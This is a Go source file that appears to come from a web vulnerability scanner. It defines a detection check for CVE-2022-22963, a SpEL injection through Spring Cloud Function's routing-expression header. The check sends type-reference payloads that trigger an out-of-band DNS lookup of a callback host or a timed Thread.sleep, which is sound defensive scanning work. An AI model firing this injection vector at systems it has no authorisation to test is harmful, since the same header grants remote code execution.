package apps

import (
	"context"
	"fmt"
	"net/http"
	"net/url"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/oob"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(SpringCloudFunction{}) }

const (
	ruleSCFRouting = "app.spring-cloud-function.cve-2022-22963"
	scfHeader      = "spring.cloud.function.routing-expression"
)

// scfDelays are the sleeps the timing proof asks for, in seconds.
var scfDelays = []int{4, 7}

// SpringCloudFunction checks Spring Cloud Function's function router for
// CVE-2022-22963 (3.1.6, 3.2.2, and earlier): the
// spring.cloud.function.routing-expression header is evaluated as SpEL
// with a full evaluation context, so type references (T(...)) reach any
// Java class: code execution without credentials. Fixed releases evaluate
// the header in a restricted context, which still does arithmetic and
// strings, so only a type reference tells them apart.
//
// Where the site shows Java and POST /functionRouter exists, it sends a
// routing expression with a type reference: with --oob,
// T(java.net.InetAddress).getByName(<callback host>), a DNS lookup made
// from Java (certain when it arrives); at --level intrusive,
// T(java.lang.Thread).sleep, 4 and then 7 seconds, timed against the
// router without the header before and after (certain). Nothing else
// runs. Validated on 3.2.2 and 3.2.3 in test/labs/spring-cloud-function.
type SpringCloudFunction struct{}

func (SpringCloudFunction) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.spring-cloud-function",
		Name: "Spring Cloud Function routing expression SpEL injection (CVE-2022-22963)",
		Description: "On Java sites with Spring Cloud Function's /functionRouter, sends a routing-expression header with a " +
			"type reference: with --oob, a DNS lookup of the callback host made from Java. Nothing else runs.",
		Phase:         engine.PhaseActive,
		Requires:      []engine.Requirement{stack.Needs(stack.Language, "java")},
		Intrusiveness: engine.Safe,
		Escalates: []engine.Escalation{{Level: engine.Intrusive, Adds: "T(java.lang.Thread).sleep in the routing expression, " +
			"4 and 7 seconds, timed: confirmed without --oob."}},
		Tags:  []string{"apps", "spring", "java", "rce", "injection"},
		Rules: []string{ruleSCFRouting},
	}
}

func (SpringCloudFunction) Run(ctx context.Context, env *engine.Env) error {
	router := env.Target.ResolveReference(&url.URL{Path: "/functionRouter"}).String()
	post := func(expr string) (*httpx.Exchange, time.Duration) {
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, router, strings.NewReader("yawast"))
		if err != nil {
			return nil, 0
		}
		req.Header.Set("Content-Type", "text/plain")
		if expr != "" {
			// As written: Spring Cloud Function looks the header up in its
			// message headers by exact name, which Header.Set would
			// capitalize.
			req.Header[scfHeader] = []string{expr}
		}
		start := time.Now()
		ex, err := env.HTTP.Do(req)
		if err != nil {
			return nil, 0
		}
		return ex, time.Since(start)
	}
	// The router exists: anything but not found.
	if ex, _ := post(""); ex == nil || ex.Response.StatusCode == http.StatusNotFound || ex.Response.StatusCode == http.StatusMethodNotAllowed {
		return nil
	}
	loc := finding.Location{URL: router, Method: http.MethodPost, Parameter: scfHeader, ParameterIn: "header"}
	if env.Settings.OOB != nil {
		sent := &inject.OOBProbe{}
		var payload string
		host, ok := env.OOBHost(func(is []oob.Interaction) (finding.Finding, bool) {
			return finding.Finding{RuleID: ruleSCFRouting, Confidence: finding.ConfidenceCertain, Location: loc,
				Evidence: inject.OOBEvidence(sent, payload, is, map[string]string{"header": scfHeader})}, true
		})
		if ok {
			payload = fmt.Sprintf("T(java.net.InetAddress).getByName('%s')", host)
			if ex, _ := post(payload); ex != nil {
				sent.Sent(ex)
			}
		}
	}
	if !env.Allows(engine.Intrusive) {
		return nil
	}
	var notes []string
	var last *httpx.Exchange
	var payload string
	for _, d := range scfDelays {
		_, before := post("")
		payload = fmt.Sprintf("T(java.lang.Thread).sleep(%d)", d*1000)
		ex, took := post(payload)
		_, after := post("")
		delay := time.Duration(d) * time.Second
		if ex == nil || took < delay || took-max(before, after) < delay-time.Second {
			return nil
		}
		last = ex
		notes = append(notes, fmt.Sprintf("sleep %ds answered in %.1fs (without the header: %.1fs, %.1fs)", d, took.Seconds(), before.Seconds(), after.Seconds()))
	}
	ev := last.Evidence()
	ev.Payload = scfHeader + ": " + payload
	ev.Data = map[string]string{"timing": strings.Join(notes, "; ")}
	env.Emit(finding.Finding{RuleID: ruleSCFRouting, Confidence: finding.ConfidenceCertain, Location: loc, Evidence: ev})
	return nil
}
